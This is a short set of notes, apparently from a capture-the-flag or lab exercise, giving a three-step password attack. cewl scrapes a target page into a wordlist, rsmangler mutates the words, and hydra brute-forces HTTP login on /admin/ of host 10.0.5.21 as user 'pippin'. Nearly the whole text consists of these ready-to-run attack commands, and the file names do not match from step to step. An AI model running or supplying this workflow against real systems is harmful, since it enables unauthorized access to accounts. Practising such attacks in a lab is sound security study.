`cewl -d 1 http://'website ip or address here /bios/frodo` (path)' `-w frodo.txt` (file to put it in)
next you thin the file taking out unecessary words

`rsmangler --file frodo.small.txt `(the file being mangled) `-x 12 -m 9 -l -s -e -i -p -u -a --output samwise.mangled.txt` (output file)

`hydra -l pippin` (user) `-P pippin.mangled.txt` (output of rsmangler) `-s 80 -f 10.0.5.21` (site you gathered the text from) `http-get /admin/`
